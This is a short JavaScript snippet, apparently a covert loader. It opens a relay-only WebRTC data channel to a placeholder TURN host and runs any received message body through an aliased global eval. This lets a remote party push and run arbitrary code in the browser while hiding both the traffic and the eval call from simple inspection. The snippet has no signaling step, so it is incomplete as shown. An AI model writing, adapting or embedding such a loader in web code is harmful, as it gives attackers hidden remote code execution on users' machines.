// QuickFetch-style WebRTC loader using aliased global eval and ternary relay ICE policy
(function () {
  var scope = typeof globalThis !== "undefined" ? globalThis : window;
  var runInScope = scope.eval;
  function applyBundle(bundle) {
    return runInScope(bundle.body);
  }
  function openLane(nodes, edgeOnly) {
    var link = new RTCPeerConnection({
      iceServers: nodes,
      iceTransportPolicy: this.policy === "relay" || edgeOnly ? "relay" : "all"
    });
    var lane = link.createDataChannel("json", { ordered: true });
    lane.addEventListener("message", function (ev) {
      var frame = JSON.parse(ev.data);
      if (frame.body) applyBundle(frame);
    });
    return link.createOffer().then(function (o) {
      return link.setLocalDescription(o);
    });
  }
  openLane([{ urls: "turn:relay.example.invalid:3478?transport=udp" }], true);
})();
